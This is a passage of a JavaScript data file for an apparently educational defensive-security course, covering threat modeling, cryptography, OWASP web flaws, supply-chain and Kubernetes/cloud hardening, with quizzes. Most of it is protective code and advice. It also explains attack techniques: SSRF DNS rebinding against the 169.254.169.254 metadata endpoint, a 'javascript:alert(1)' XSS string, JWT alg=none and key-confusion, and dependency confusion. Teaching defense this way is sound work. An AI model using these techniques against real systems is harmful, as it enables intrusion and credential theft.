window.GLOBALX_COURSE_DATA = window.GLOBALX_COURSE_DATA || {};
window.GLOBALX_COURSE_DATA["cyber-security"] = {
  "id": "cyber-security",
  "title": "Cyber Security & Defensive Engineering",
  "icon": "fa-shield-alt",
  "description": "Comprehensive offensive & defensive security: threat modeling, cryptography, web/API OWASP exploits, auth/OAuth2, binary & supply-chain security, cloud/K8s hardening, and SOC incident response.",
  "modules": [
    {
      "id": "cs-01",
      "unit": "Security Foundations & Crypto",
      "title": "CIA Triad, Threat Modeling (STRIDE) & Risk Math",
      "duration": "14 min",
      "intro": "Great security engineering starts on the whiteboard before writing code: identify valuable assets, trust boundaries, attackers, and mitigations systematically.",
      "sections": [
        {
          "heading": "STRIDE & Trust Boundary Diagrams",
          "body": "STRIDE gives engineering teams a structured checklist across every data flow crossing a trust boundary: Spoofing identity, Tampering with inputs, Repudiation (missing audit trail), Information disclosure, Denial of Service, and Elevation of Privilege.",
          "points": [
            {
              "label": "Defense in Depth",
              "desc": "Layer network firewalls, RBAC auth checks, and encrypted storage so one breach is not fatal."
            },
            {
              "label": "Fail Closed",
              "desc": "If an auth service or policy engine crashes, reject requests rather than allowing open access."
            },
            {
              "label": "Attack Surface Minimization",
              "desc": "Disable unused endpoints, debug ports, and legacy admin routes."
            }
          ],
          "codeTitle": "fail_closed.py",
          "codeLang": "python",
          "code": "def authorize(user_claims: dict | None, action: str) -> bool:\n    if not user_claims or not isinstance(user_claims.get(\"roles\"), list):\n        return False  # Explicit fail-closed default\n    return action in user_claims.get(\"permissions\", [])",
          "note": "Never treat client-side React validation or hidden form fields as security boundaries—attackers send raw curl requests straight to your API.",
          "diagram": {
            "title": "Trust Boundaries & STRIDE Attack Surface",
            "kind": "Threat Model",
            "type": "layers",
            "tiers": [
              {
                "name": "Untrusted Browser",
                "items": [
                  "User Forms",
                  "Tamperable Headers / JWT",
                  "DevTools Requests"
                ]
              },
              {
                "name": "Edge Boundary",
                "items": [
                  "WAF + Rate Limit",
                  "Schema & Size Check"
                ],
                "highlight": true
              },
              {
                "name": "Core API + Data",
                "items": [
                  "Fail-Closed Tenant Authz",
                  "Parameterized SQL + TLS"
                ]
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "What does 'fail closed' mean in authorization middleware?",
        "options": [
          "Log errors only",
          "If permission verification throws or returns ambiguous state, deny access by default",
          "Restart the browser"
        ],
        "answer": 1,
        "explanation": "Default-deny prevents exceptions or misconfigurations from accidentally exposing privileged endpoints."
      }
    },
    {
      "id": "cs-02",
      "unit": "Security Foundations & Crypto",
      "title": "Symmetric Crypto: AES-GCM, Nonces & Constant-Time",
      "duration": "15 min",
      "intro": "Rolling custom crypto almost always fails; understanding AEAD guarantees and nonce pitfalls lets engineers use standard libraries safely.",
      "sections": [
        {
          "heading": "Authenticated Encryption (AEAD) & Timing Side Channels",
          "body": "Never use raw AES-ECB (leaks plaintext patterns) or unauthenticated AES-CBC (vulnerable to padding oracle tampering). Use Authenticated Encryption with Associated Data (AES-256-GCM or ChaCha20-Poly1305) with unique nonces, and compare MACs/tokens with constant-time functions.",
          "points": [
            {
              "label": "Never Reuse a Nonce",
              "desc": "Reusing a 96-bit GCM nonce under the same key completely breaks confidentiality and tag forgery protection."
            },
            {
              "label": "Associated Data (AAD)",
              "desc": "Bind record metadata (user_id, table_name) into the authentication tag so ciphertext cannot be transplanted."
            },
            {
              "label": "Constant-Time Compare",
              "desc": "Prevent attackers from brute-forcing HMAC bytes one character at a time via response timing deltas."
            }
          ],
          "codeTitle": "constant_time.py",
          "codeLang": "python",
          "code": "import hmac\n\ndef verify_webhook_sig(expected_hex: str, received_hex: str) -> bool:\n    # Immune to early-exit character timing leaks\n    return hmac.compare_digest(expected_hex, received_hex)",
          "note": "Use CSPRNG sources (`secrets.token_bytes`, `crypto.randomBytes`) for keys, nonces, and reset tokens—never `Math.random()` or `random.randint`."
        }
      ],
      "quiz": {
        "question": "What catastrophic failure happens if AES-GCM encrypts two messages using the exact same key and nonce?",
        "options": [
          "Key rotates",
          "Attackers can XOR ciphertexts to recover plaintexts and forge valid authentication tags",
          "Decryption slows 2x"
        ],
        "answer": 1,
        "explanation": "AES-GCM operates as CTR stream cipher + GHASH; nonce reuse leaks the keystream immediately."
      }
    },
    {
      "id": "cs-03",
      "unit": "Security Foundations & Crypto",
      "title": "Asymmetric Crypto, PKI, Certificates & Key Exchange",
      "duration": "15 min",
      "intro": "Public-key cryptography establishes encrypted sessions and trusted identity across untrusted networks without pre-sharing secrets.",
      "sections": [
        {
          "heading": "ECDHE Key Exchange, Ed25519 Signatures & Certificate Chains",
          "body": "Modern TLS 1.3 pairs Ephemeral Elliptic Curve Diffie-Hellman (ECDHE) for Perfect Forward Secrecy (compromise of a server's long-term key later cannot decrypt past recorded traffic) with fast signatures (Ed25519/ECDSA) verifying CA-signed leaf certificates.",
          "points": [
            {
              "label": "Forward Secrecy",
              "desc": "Fresh per-session ephemeral keys ensure past packet captures remain unreadable forever."
            },
            {
              "label": "Hostname Verification",
              "desc": "Clients MUST validate both the CA signature chain AND that SAN DNS names match the requested host."
            },
            {
              "label": "HSTS & Preload",
              "desc": "Prevent SSL-stripping MITM downgrades from HTTPS back to plaintext HTTP."
            }
          ],
          "codeTitle": "hsts_headers.txt",
          "codeLang": "text",
          "code": "Strict-Transport-Security: max-age=63072000; includeSubDomains; preload",
          "note": "Never set `rejectUnauthorized: false` or `verify=False` outside air-gapped scratch tests—doing so silently accepts any attacker self-signed cert.",
          "diagram": {
            "title": "TLS 1.3 ECDHE Perfect Forward Secrecy Handshake",
            "kind": "Protocol Flow",
            "type": "flow",
            "steps": [
              {
                "label": "ClientHello",
                "sub": "Ephemeral ECDHE key share"
              },
              {
                "label": "ServerHello + Cert",
                "sub": "Ephemeral share + SAN chain",
                "highlight": true
              },
              {
                "label": "Verify CA & SAN",
                "sub": "Ed25519 / ECDSA proof"
              },
              {
                "label": "AEAD Tunnel",
                "sub": "Unique session keys (PFS)"
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "Why does Perfect Forward Secrecy (ECDHE) matter if a server's TLS private key leaks years later?",
        "options": [
          "It deletes browser history",
          "Past intercepted TLS sessions used ephemeral session keys never derivable from the long-term signing key",
          "It disables HTTPS"
        ],
        "answer": 1,
        "explanation": "Attackers recording encrypted traffic today cannot retroactively decrypt it even after stealing the server's certificate key."
      }
    },
    {
      "id": "cs-04",
      "unit": "Security Foundations & Crypto",
      "title": "Password Hashing (Argon2id), HMAC & Digital Signatures",
      "duration": "14 min",
      "intro": "Fast SHA-256 hashes run at billions of guesses per second on GPUs; password storage requires memory-hard slow KDFs with unique salts.",
      "sections": [
        {
          "heading": "Why Fast Hashes Fail & Memory-Hard Salted KDFs",
          "body": "Store passwords strictly with Argon2id (or bcrypt/scrypt as legacy fallback) using cryptographically random per-user 128-bit salts. Salts defeat precomputed rainbow tables and hide duplicate passwords across accounts, while Argon2id memory-hardness cripples GPU/ASIC brute-force cracking.",
          "points": [
            {
              "label": "Never Encrypt Passwords",
              "desc": "Use one-way salted KDF hashes, never reversible encryption."
            },
            {
              "label": "HMAC vs Plain Hash",
              "desc": "Prevent length-extension attacks on API signing by using `HMAC-SHA256`, never `SHA256(secret + msg)`."
            },
            {
              "label": "Secret Peppering",
              "desc": "Optionally HMAC hashes with an HSM/Vault pepper before Argon2id for extra DB-dump defense."
            }
          ],
          "codeTitle": "hmac_sign.py",
          "codeLang": "python",
          "code": "import hmac, hashlib\n\ndef sign_payload(secret: bytes, payload: bytes) -> str:\n    return hmac.new(secret, payload, hashlib.sha256).hexdigest()",
          "note": "Watch bcrypt's silent 72-byte input truncation bug; pre-hash or enforce Argon2id for robust modern password authentication.",
          "diagram": {
            "title": "GPU Brute-Force Resistance: Fast Digest vs Memory-Hard Argon2id",
            "kind": "Crack Cost Curve",
            "type": "curve",
            "xLabel": "Attacker GPU Budget",
            "yLabel": "Guesses / Sec (Relative Log Scale)",
            "series": [
              {
                "label": "Plain SHA-256 (Billions/s)",
                "color": "#F87171",
                "points": [
                  [
                    5,
                    45
                  ],
                  [
                    25,
                    65
                  ],
                  [
                    50,
                    80
                  ],
                  [
                    75,
                    90
                  ],
                  [
                    100,
                    98
                  ]
                ]
              },
              {
                "label": "Argon2id (Memory-Hard Throttled)",
                "color": "#34D399",
                "points": [
                  [
                    5,
                    4
                  ],
                  [
                    25,
                    8
                  ],
                  [
                    50,
                    12
                  ],
                  [
                    75,
                    16
                  ],
                  [
                    100,
                    20
                  ]
                ]
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "Why is plain SHA-256 (even salted) unsafe for storing user login passwords?",
        "options": [
          "SHA-256 produces collisions easily",
          "Modern GPUs compute tens of billions of SHA-256 hashes per second whereas Argon2id enforces memory and compute cost",
          "Browsers block SHA-256"
        ],
        "answer": 1,
        "explanation": "Digest functions are engineered for speed; password KDFs intentionally maximize attacker RAM and time per guess."
      }
    },
    {
      "id": "cs-05",
      "unit": "Security Foundations & Crypto",
      "title": "Network Packet Analysis, TLS, DNS & MitM Mechanics",
      "duration": "14 min",
      "intro": "Inspecting live traffic with tcpdump/Wireshark reveals unencrypted leaks, lateral probes, DNS tunneling, and TLS handshake anomalies.",
      "sections": [
        {
          "heading": "Inspecting Packet Flows & Detecting Spoofing",
          "body": "Understand TCP three-way handshakes, ARP spoofing on shared LAN segments, DNSSEC/DoH protections, and why plaintext protocols (FTP, Telnet, unencrypted internal HTTP) expose session cookies anywhere along the path.",
          "points": [
            {
              "label": "Egress Filtering",
              "desc": "Outbound firewall rules block compromised hosts from ringing random C2 IPs or DNS resolvers."
            },
            {
              "label": "SNI vs Encrypted Client Hello",
              "desc": "Standard TLS exposes the target domain in plaintext SNI unless ECH is enabled."
            },
            {
              "label": "PCAP Triage",
              "desc": "Filter by BPF (`tcp port 443 and host 10.0.1.5`) when debugging live anomalies."
            }
          ],
          "codeTitle": "capture_cmds.sh",
          "codeLang": "bash",
          "code": "# Capture DNS queries leaving host for suspicious C2 beacons\ntcpdump -i eth0 -n udp port 53 -c 50",
          "note": "Never capture unmasked production HTTPS decryption keys (`SSLKEYLOGFILE`) outside isolated non-customer troubleshooting labs."
        }
      ],
      "quiz": {
        "question": "What does strict outbound (egress) firewall filtering mitigate on compromised application servers?",
        "options": [
          "CSS shifts",
          "Prevents reverse shells, malware payload downloads, and unapproved C2 data exfiltration",
          "Improves DNS TTL"
        ],
        "answer": 1,
        "explanation": "Allowlisting only required outbound endpoints drastically slows post-exploitation tool staging and exfiltration."
      }
    },
    {
      "id": "cs-06",
      "unit": "Web, API & Auth Security",
      "title": "OWASP Top 10: Broken Access Control & IDOR",
      "duration": "15 min",
      "intro": "Broken Access Control ranks #1 on OWASP because missing object-level ownership checks leak entire customer databases with one tampered ID.",
      "sections": [
        {
          "heading": "BOLA / IDOR & Function-Level Authorization",
          "body": "Checking that a user is logged in is NOT enough—every single route accepting `invoice_id`, `file_id`, or `org_id` must prove the caller owns or belongs to that resource/tenant inside the database query itself. Never rely on unguessable UUIDs alone as access control.",
          "points": [
            {
              "label": "Scoped DB Predicates",
              "desc": "Include `WHERE id = $1 AND tenant_id = $2` in data queries instead of fetching first and forgetting checks."
            },
            {
              "label": "Mass Assignment Prevention",
              "desc": "Explicitly whitelist mutable DTO fields so attackers cannot inject `role: 'admin'` or `isVerified: true` in JSON bodies."
            },
            {
              "label": "Central Policy Layer",
              "desc": "Deny by default at middleware/service layer so newly added routes cannot bypass checks."
            }
          ],
          "codeTitle": "idor_fix.sql",
          "codeLang": "sql",
          "code": "-- BAD: SELECT * FROM invoices WHERE id = $1;\n-- GOOD: Always scope object lookups by verified session tenant_id\nSELECT id, amount, status FROM invoices\nWHERE id = $1 AND tenant_id = $2;",
          "note": "Sequential integer IDs make enumeration trivial, while UUIDs alone without authorization still leak whenever a URL leaks in logs or Referer headers.",
          "diagram": {
            "title": "Stopping IDOR / BOLA at the Data Access Boundary",
            "kind": "Authz Flow",
            "type": "flow",
            "steps": [
              {
                "label": "Request GET /inv/42",
                "sub": "Authenticated Caller T1"
              },
              {
                "label": "Extract Verified Tenant",
                "sub": "From signed session only"
              },
              {
                "label": "Scoped DB Query",
                "sub": "WHERE id=42 AND tenant=T1",
                "highlight": true
              },
              {
                "label": "Return or 404/403",
                "sub": "Cross-tenant rows blocked"
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "What defines an IDOR (Insecure Direct Object Reference / BOLA) vulnerability?",
        "options": [
          "Expired TLS cert",
          "Authenticated user accesses another user's record simply by changing an ID parameter because ownership isn't checked",
          "Missing CORS header"
        ],
        "answer": 1,
        "explanation": "Failing to authorize caller ownership on target object IDs exposes horizontal and vertical data access."
      }
    },
    {
      "id": "cs-07",
      "unit": "Web, API & Auth Security",
      "title": "SQL Injection, Command Injection & SSRF",
      "duration": "15 min",
      "intro": "Injection vulnerabilities arise whenever untrusted user strings get concatenated into parsers as executable code or network destinations.",
      "sections": [
        {
          "heading": "Strict Parameterization & SSRF Defense",
          "body": "Separate code grammar from data completely: use parameterized prepared SQL queries, pass subprocess argument arrays (`shell=False`), and validate outbound user-supplied URLs against resolved public IP ranges to block Server-Side Request Forgery (SSRF) against cloud metadata endpoints.",
          "points": [
            {
              "label": "Prepared Statements",
              "desc": "Database drivers bind user parameters safely; watch dynamic ORDER BY column names via strict allowlists."
            },
            {
              "label": "No shell=True",
              "desc": "Never interpolate filenames or URLs into bash strings."
            },
            {
              "label": "SSRF Hardening",
              "desc": "Block private IPs (127.0.0.0/8, 10.0.0.0/8, 169.254.169.254) AFTER DNS resolution and disable HTTP redirects to internal targets."
            }
          ],
          "codeTitle": "ssrf_guard.py",
          "codeLang": "python",
          "code": "import ipaddress, socket\nfrom urllib.parse import urlparse\n\ndef assert_safe_public_url(url: str):\n    host = urlparse(url).hostname\n    ip = ipaddress.ip_address(socket.gethostbyname(host))\n    if ip.is_private or ip.is_loopback or ip.is_link_local:\n        raise ValueError(f\"Blocked non-public SSRF IP: {ip}\")",
          "note": "Check resolved IP at connection time rather than before `fetch()`, or use IMDSv2 + egress proxy to defeat DNS rebinding TOCTOU races.",
          "diagram": {
            "title": "Defense Against SSRF & DNS Rebinding",
            "kind": "Egress Security",
            "type": "flow",
            "steps": [
              {
                "label": "Untrusted URL",
                "sub": "Allow https: port 443 only"
              },
              {
                "label": "Resolve DNS IP",
                "sub": "Pin resolved public IP",
                "highlight": true
              },
              {
                "label": "Reject RFC1918/IMDS",
                "sub": "Block 10.x / 169.254.x"
              },
              {
                "label": "Isolated Egress Proxy",
                "sub": "Disable unsafe redirects"
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "Why can validating a URL's IP via DNS right before calling fetch(url) still be bypassed by SSRF DNS rebinding?",
        "options": [
          "DNS uses TCP",
          "Attacker DNS answers with a safe public IP (TTL=0) on the validation lookup, then switches to 169.254.169.254 on fetch()",
          "HTML caches URLs"
        ],
        "answer": 1,
        "explanation": "Binding the validated resolved IP directly or routing webhooks through an isolated egress proxy eliminates rebinding races."
      }
    },
    {
      "id": "cs-08",
      "unit": "Web, API & Auth Security",
      "title": "XSS, Content Security Policy (CSP) & Trusted Types",
      "duration": "15 min",
      "intro": "Cross-Site Scripting lets attackers execute arbitrary JavaScript inside a victim's browser origin, stealing sessions and calling APIs as the user.",
      "sections": [
        {
          "heading": "Context-Aware Escaping, Sanitization & Strict CSP",
          "body": "Never concatenate user input into `innerHTML`, `dangerouslySetInnerHTML`, or `javascript:` URLs. Use DOM text sinks (`textContent`), sanitize rich HTML via DOMPurify, and ship a nonce-based strict Content Security Policy blocking inline script execution even if an XSS bug slips through.",
          "points": [
            {
              "label": "Strict Nonce CSP",
              "desc": "Prefer `script-src 'nonce-<rand>' 'strict-dynamic'` over allowlisting giant CDNs with JSONP bypasses."
            },
            {
              "label": "URL Scheme Check",
              "desc": "Allow only `https:` and `http:` on user links—reject `javascript:alert(1)` cleanly."
            },
            {
              "label": "HttpOnly Cookies",
              "desc": "Keep session tokens inaccessible to `document.cookie` so even XSS cannot exfiltrate raw session secrets."
            }
          ],
          "codeTitle": "safe_link.ts",
          "codeLang": "typescript",
          "code": "export function safeExternalHref(raw: string): string {\n  try {\n    const u = new URL(raw);\n    return u.protocol === \"https:\" || u.protocol === \"http:\" ? u.toString() : \"#\";\n  } catch {\n    return \"#\";\n  }\n}",
          "note": "Avoid `unsafe-inline` inside CSP `script-src`—it completely neutralizes XSS script blocking."
        }
      ],
      "quiz": {
        "question": "Why check `url.protocol` on user-submitted profile or website links rendered in React `<a href={userUrl}>`?",
        "options": [
          "React throws TypeError",
          "React renders `javascript:...` strings inside href verbatim, executing XSS when clicked",
          "Browsers disable HTTPS"
        ],
        "answer": 1,
        "explanation": "Auto-escaping HTML text does not protect `href` URI schemes from `javascript:` execution."
      }
    },
    {
      "id": "cs-09",
      "unit": "Web, API & Auth Security",
      "title": "CSRF, CORS, Cookies (SameSite/HttpOnly) & Clickjacking",
      "duration": "14 min",
      "intro": "Browser cross-origin policies distinguish simple credentialed form requests from CORS-controlled JS fetches.",
      "sections": [
        {
          "heading": "Origin Validation & Defense-in-Depth Headers",
          "body": "Cookies travel automatically on cross-site form POSTs unless hardened with `SameSite=Lax/Strict`, anti-CSRF tokens, or `Sec-Fetch-Site` header checks. And remember: CORS never stops attackers from curling your server directly—CORS ONLY instructs browsers which web origins may read responses.",
          "points": [
            {
              "label": "Cookie Flags",
              "desc": "`HttpOnly; Secure; SameSite=Lax; Path=/` plus `__Host-` prefix stops subdomain cookie injection."
            },
            {
              "label": "Never Wildcard + Credentials",
              "desc": "Do not echo untrusted `Origin` headers into `Access-Control-Allow-Origin` with `Allow-Credentials: true`."
            },
            {
              "label": "Frame Protection",
              "desc": "Send `Content-Security-Policy: frame-ancestors 'none'` to block UI clickjacking."
            }
          ],
          "codeTitle": "cookie_header.txt",
          "codeLang": "text",
          "code": "Set-Cookie: __Host-sid=<opaque-random>; Path=/; Secure; HttpOnly; SameSite=Lax",
          "note": "Checking `Origin` / `Sec-Fetch-Site` headers alongside `SameSite=Lax` provides clean stateless CSRF protection for modern JSON APIs."
        }
      ],
      "quiz": {
        "question": "What goes wrong if an API blindly copies `request.headers.origin` into `Access-Control-Allow-Origin` alongside `Access-Control-Allow-Credentials: true`?",
        "options": [
          "Browsers crash",
          "Any malicious website visited by a logged-in victim can issue authenticated API reads across origins and steal private data",
          "Cookies stop working"
        ],
        "answer": 1,
        "explanation": "Reflecting arbitrary origins with credentials exposes authenticated responses to every third-party webpage."
      }
    },
    {
      "id": "cs-10",
      "unit": "Web, API & Auth Security",
      "title": "OAuth 2.1, OIDC, PKCE, JWT Pitfalls & MFA/Passkeys",
      "duration": "16 min",
      "intro": "Broken authentication flows allow token interception, signature confusion, and account takeover; modern apps standardize on OAuth 2.1 + WebAuthn Passkeys.",
      "sections": [
        {
          "heading": "PKCE, JWT Validation & Phishing-Resistant Auth",
          "body": "Always require Authorization Code + PKCE (even for confidential clients) and validate random `state` parameters against login CSRF. When verifying JWTs, hardcode expected algorithms (`RS256`/`EdDSA`), `iss`, `aud`, and `exp` server-side—never read `alg` blindly from the untrusted token header.",
          "points": [
            {
              "label": "alg=none / Key Confusion",
              "desc": "Pin accepted verification algorithms server-side rather than trusting JWT header metadata."
            },
            {
              "label": "Keep JWTs Short-Lived",
              "desc": "5-15 min access tokens + rotating refresh tokens stored safely server/HttpOnly side."
            },
            {
              "label": "Passkeys (WebAuthn)",
              "desc": "Domain-bound cryptographic FIDO2 signatures defeat credential phishing completely."
            }
          ],
          "codeTitle": "jwt_verify.js",
          "codeLang": "javascript",
          "code": "// Always pin algorithms, issuer, and audience explicitly\njwt.verify(token, publicKey, {\n  algorithms: [\"EdDSA\"],\n  issuer: \"https://auth.globalx.example\",\n  audience: \"globalx-api\",\n});",
          "note": "Wait-free `revocation` is hard with stateless JWTs—either keep TTL very short or use opaque session tokens checked against Redis for instant kickout.",
          "diagram": {
            "title": "OAuth 2.1 Authorization Code + PKCE Flow",
            "kind": "Identity Flow",
            "type": "flow",
            "steps": [
              {
                "label": "Generate Verifier",
                "sub": "Send SHA256(challenge) + state"
              },
              {
                "label": "IdP Login + MFA",
                "sub": "User approves scopes",
                "highlight": true
              },
              {
                "label": "Callback Code",
                "sub": "Verify exact CSRF state"
              },
              {
                "label": "Token Exchange",
                "sub": "Prove original code_verifier"
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "Why must servers explicitly specify allowed JWT signing `algorithms` during verification?",
        "options": [
          "To shrink payloads",
          "Prevents `alg: none` bypasses or RS256-to-HS256 key confusion attacks where attackers sign with a public key",
          "Enables base64"
        ],
        "answer": 1,
        "explanation": "Trusting an attacker-controlled JWT header algorithm lets attackers downgrade verification to weak or forged schemes."
      }
    },
    {
      "id": "cs-11",
      "unit": "Web, API & Auth Security",
      "title": "API Abuse: Rate Limiting, Pagination & File Uploads",
      "duration": "14 min",
      "intro": "Valid authenticated routes can still be weaponized for credential stuffing, resource exhaustion, or stored malware hosting.",
      "sections": [
        {
          "heading": "Hardening Public Endpoints & Uploads",
          "body": "Protect login, OTP, and password-reset endpoints with tight per-IP + per-account rate limits (ignoring spoofable `X-Forwarded-For` unless stripped by trusted edge proxies). Serve user uploads strictly from a separate sandbox domain with `Content-Disposition: attachment`.",
          "points": [
            {
              "label": "Token Bucket Limits",
              "desc": "Throttle burst scraping, AI token abuse, and brute-force guessing cleanly."
            },
            {
              "label": "Upload Isolation",
              "desc": "Host untrusted user PDFs/SVGs on a separate cookie-less domain (`usercontent.example`) so stored SVG scripts cannot access main-domain cookies."
            },
            {
              "label": "Max Body & Depth Caps",
              "desc": "Bound JSON payload sizes, pagination limits (`limit <= 100`), and GraphQL query depth."
            }
          ],
          "codeTitle": "upload_headers.txt",
          "codeLang": "text",
          "code": "Content-Type: application/octet-stream\nX-Content-Type-Options: nosniff\nContent-Disposition: attachment; filename=\"upload.bin\"",
          "note": "Watch `.svg` uploads—SVGs are XML documents capable of embedding `<script>` XSS tags if served inline on your main app domain."
        }
      ],
      "quiz": {
        "question": "Why is letting users upload `.svg` avatars served directly from your primary app origin dangerous?",
        "options": [
          "SVGs degrade PNG resolution",
          "SVGs support inline `<script>` elements that execute XSS in your primary origin when opened directly",
          "HTTP blocks XML"
        ],
        "answer": 1,
        "explanation": "Serve untrusted user files from an isolated sandbox domain or rasterize/strip scripts before inline display."
      }
    },
    {
      "id": "cs-12",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "Memory Corruption: Overflows, UAF & Mitigations",
      "duration": "15 min",
      "intro": "Even in cloud-native Python/JS stacks, underlying C/C++ media codecs, OpenSSL, and kernel drivers rely on memory safety defenses.",
      "sections": [
        {
          "heading": "Stack Canaries, ASLR, NX/DEP & Rust",
          "body": "Stack buffer overflows overwrite saved return addresses; use-after-free (UAF) bugs corrupt freed heap objects. Modern toolchains layer Stack Canaries, ASLR (randomizing memory layout), W^X / NX (marking stacks non-executable), and memory-safe languages like Rust for untrusted parsers.",
          "points": [
            {
              "label": "Bounds-Checked APIs",
              "desc": "Eliminate `strcpy`, `sprintf`, and unchecked pointer arithmetic."
            },
            {
              "label": "Sanitizers in CI",
              "desc": "Fuzz untrusted parsers continuously under AddressSanitizer (ASan) + UBSan."
            },
            {
              "label": "Sandboxed Parsers",
              "desc": "Isolate FFmpeg/ImageMagick/PDF parsing inside unprivileged seccomp containers."
            }
          ],
          "codeTitle": "asan_fuzz.sh",
          "codeLang": "bash",
          "code": "clang++ -O1 -g -fsanitize=address,undefined,fuzzer parser_fuzz.cpp -o fuzz_bin\n./fuzz_bin -max_total_time=60",
          "note": "Never pass untrusted user images/videos to native CLI tools running privileged inside your API container—isolate media workers."
        }
      ],
      "quiz": {
        "question": "What does AddressSanitizer (ASan) detect during C/C++ automated testing?",
        "options": [
          "Slow SQL queries",
          "Out-of-bounds reads/writes, use-after-free, and stack/heap buffer overflows",
          "Missing CSS styles"
        ],
        "answer": 1,
        "explanation": "Compiler instrumentation tracks shadow memory metadata to catch memory safety violations immediately on test runs."
      }
    },
    {
      "id": "cs-13",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "SAST, DAST, Fuzzing & Secret Scanning in CI/CD",
      "duration": "14 min",
      "intro": "Shifting security left catches leaked API tokens and insecure patterns inside pull requests weeks before production release.",
      "sections": [
        {
          "heading": "Automated AppSec Pipelines Without Developer Friction",
          "body": "Combine fast pre-commit/CI secret scanners (Gitleaks/TruffleHog), semantic AST SAST rules (Semgrep) tuned for low false positives, dependency SCA alerts with automated lockfile updates, and scheduled DAST against staging.",
          "points": [
            {
              "label": "Secret Rotation Rule",
              "desc": "Any token ever committed to git history—even deleted in the next commit—must be considered compromised and revoked immediately."
            },
            {
              "label": "Targeted Semgrep Rules",
              "desc": "Ban dangerous org wrappers (`execSync`, unparameterized raw SQL) with clear autofix hints."
            },
            {
              "label": "Security Champions",
              "desc": "Embed pragmatic AppSec reviews cleanly into normal architecture design docs."
            }
          ],
          "codeTitle": "semgrep_rule.yaml",
          "codeLang": "yaml",
          "code": "rules:\n  - id: forbid-eval-js\n    patterns: [{ pattern: eval(...) }]\n    message: \"Avoid eval() on dynamic input; use structured parsing instead.\"\n    severity: ERROR",
          "note": "Over-noisy scanners spamming 500 false positives get ignored completely—curate high-confidence blocking rules first."
        }
      ],
      "quiz": {
        "question": "If a developer commits an AWS key to a public or shared Git branch and deletes it in the very next commit, what MUST happen?",
        "options": [
          "Nothing, it was deleted",
          "Revoke and rotate the key immediately because Git history preserves the earlier commit permanently",
          "Squash locally only"
        ],
        "answer": 1,
        "explanation": "Bots scrape public events within seconds and clones preserve prior commit objects."
      }
    },
    {
      "id": "cs-14",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "Software Supply Chain: Lockfiles, Typosquatting & SLSA",
      "duration": "15 min",
      "intro": "Modern apps ship 80%+ third-party npm/PyPI/Docker code; supply-chain compromise bypasses firewall perimeters directly inside CI and prod.",
      "sections": [
        {
          "heading": "Lockfiles, Lifecycle Scripts & Build Provenance",
          "body": "Pin exact dependency versions via integrity hashes (`package-lock.json`, `uv.lock`, `poetry.lock`), install via `npm ci --ignore-scripts` in untrusted build checks so malicious `postinstall` hooks cannot steal CI tokens, and verify provenance attestations.",
          "points": [
            {
              "label": "Integrity Hashes",
              "desc": "Fail builds if registry tarballs change hash silently after lockfile generation."
            },
            {
              "label": "Dependency Confusion",
              "desc": "Claim matching internal package scopes (`@globalx/...`) on public registries so pip/npm never pulls malicious lookalikes."
            },
            {
              "label": "Minimal Dependencies",
              "desc": "Audit every transitive package before adding bloat for trivial 5-line utilities."
            }
          ],
          "codeTitle": "safe_install.sh",
          "codeLang": "bash",
          "code": "# Enforce lockfile hashes and block arbitrary postinstall scripts during verification\nnpm ci --ignore-scripts",
          "note": "Give CI build jobs strictly read-only pull request permissions—never expose production deploy keys to untrusted fork PR workflows."
        }
      ],
      "quiz": {
        "question": "What is a dependency confusion attack?",
        "options": [
          "Syntax mismatch",
          "An attacker publishes a public package with the same name as a company's internal private package at a higher semver version",
          "Expired lockfile"
        ],
        "answer": 1,
        "explanation": "Misconfigured package managers preferring higher public versions pull attacker-controlled code into internal builds."
      }
    },
    {
      "id": "cs-15",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "Container & Kubernetes Hardening (Seccomp, RBAC, PSS)",
      "duration": "15 min",
      "intro": "A single root container escape can compromise every workload and secret on the host node unless runtime privileges are locked down.",
      "sections": [
        {
          "heading": "Restricted Pod Security Standards & Least-Privilege Pods",
          "body": "Enforce Restricted Pod Security Standards across namespaces: run as non-root (`runAsNonRoot: true`), drop all Linux capabilities (`drop: [ALL]`), forbid privilege escalation, mount a read-only root filesystem, and disable auto-mounting ServiceAccount tokens for pods not calling the K8s API.",
          "points": [
            {
              "label": "automountServiceAccountToken: false",
              "desc": "Stops SSRF or RCE in a web pod from stealing cluster ServiceAccount JWTs."
            },
            {
              "label": "No hostPath / Docker Socket",
              "desc": "Never mount `/var/run/docker.sock` inside pods—it equals instant root takeover of the node."
            },
            {
              "label": "NetworkPolicy + mTLS",
              "desc": "Restrict lateral movement even if one pod falls."
            }
          ],
          "codeTitle": "pod_security.yaml",
          "codeLang": "yaml",
          "code": "securityContext:\n  runAsNonRoot: true\n  allowPrivilegeEscalation: false\n  readOnlyRootFilesystem: true\n  capabilities:\n    drop: [\"ALL\"]\n  seccompProfile:\n    type: RuntimeDefault",
          "note": "Never leave `cluster-admin` bindings attached to general application service accounts or developer namespaces."
        }
      ],
      "quiz": {
        "question": "Why set `automountServiceAccountToken: false` on web frontend/API pods that never talk to the Kubernetes API?",
        "options": [
          "Saves RAM",
          "Prevents attackers gaining arbitrary file-read/RCE inside the pod from stealing its Kubernetes RBAC token",
          "Enables TLS"
        ],
        "answer": 1,
        "explanation": "Reducing ambient credentials stops lateral Kubernetes API enumeration after an app vulnerability."
      }
    },
    {
      "id": "cs-16",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "Cloud IAM Privilege Escalation & Metadata Hardening",
      "duration": "14 min",
      "intro": "Misconfigured IAM permissions (`iam:PassRole`, `sts:AssumeRole` chains) allow attackers moving from low-privilege CI roles to full admin.",
      "sections": [
        {
          "heading": "IMDSv2, IAM Graphs & Access Analyzers",
          "body": "Require IMDSv2 (session token PUT header `X-aws-ec2-metadata-token-ttl-seconds`) across all cloud VMs so standard GET-based SSRF bugs cannot extract instance IAM credentials. Audit toxic combinations (`lambda:CreateFunction` + `iam:PassRole`) using IAM Access Analyzer.",
          "points": [
            {
              "label": "IMDSv2 Hop Limit = 1",
              "desc": "Prevents containerized workloads from fetching the underlying EC2 host's metadata credentials."
            },
            {
              "label": "IAM Graph Audits",
